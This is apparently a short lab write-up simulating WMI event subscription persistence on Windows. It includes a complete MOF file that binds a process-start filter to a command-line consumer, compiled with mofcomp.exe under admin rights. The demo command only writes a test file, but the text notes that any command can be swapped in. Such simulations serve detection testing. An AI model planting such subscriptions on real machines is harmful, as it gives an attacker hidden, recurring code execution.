# WMI Subscription Event


## The Attack Simulation 

for this simulation I will be using Managed Object Format (MOF) and mofcomp.exe to compile it but there are so many other ways to do this as well.

MOF file content:

>#pragma namespace ("\\\\.\\root\\subscription")
instance of __EventFilter as $Filter
{
    Name = "Process Start Test Filter";
    EventNamespace = "root\\cimv2";
    Query = "SELECT * FROM __InstanceCreationEvent WITHIN 2 WHERE TargetInstance ISA \"Win32_Process\"";
    QueryLanguage = "WQL";
};
instance of CommandLineEventConsumer as $Consumer
{
    Name = "Process Start Test Consumer";
    CommandLineTemplate = "C:\\Windows\\System32\\cmd.exe /c echo testing the mof file>> C:\\Windows\\Temp\\ test.txt";
};
instance of __FilterToConsumerBinding
{
    Filter = $Filter;
    Consumer = $Consumer;
};

in this file you can put any conditions you want under __EventFilter and any command you want to run under CommandLineEventConsumer, but you do not have to use these conditions or even classes for this test I just went with this logic "when any windows process runs create the test.txt file in C\Windows\Temp dir containing testing the mof file".

_for this attack you need Admin privileges. _

then I started cmd as admin and compiled the file using mofcomp.exe

<img width="1460" height="181" alt="1" src="https://github.com/user-attachments/assets/27f43df3-b55a-4697-b871-830d8f9b511d" />

then after running a windows process like notepad.exe the command is executed and creates the file.

<img width="299" height="54" alt="image" src="https://github.com/user-attachments/assets/ba82b2e9-e3ce-4071-9b62-6f72708286d2" />

<img width="1363" height="603" alt="image" src="https://github.com/user-attachments/assets/fde4b2a6-2471-4889-9373-df92dc971f05" />

